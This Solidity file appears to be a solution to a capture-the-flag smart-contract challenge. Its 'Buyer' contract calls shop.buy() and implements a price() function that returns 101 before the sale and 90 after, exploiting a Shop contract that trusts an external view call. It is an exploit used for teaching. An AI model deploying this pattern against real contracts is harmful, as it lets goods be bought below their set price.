//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Shop} from "./Shop.sol";

contract Buyer {
    Shop shop;

    constructor(Shop _shop) {
        shop = _shop;
    }

    function attack() external {
        shop.buy();
    }

    function price() external view returns (uint256) {
        if (shop.isSold() == false) {
            return 101;
        } else {
            return 90;
        }
    }
}
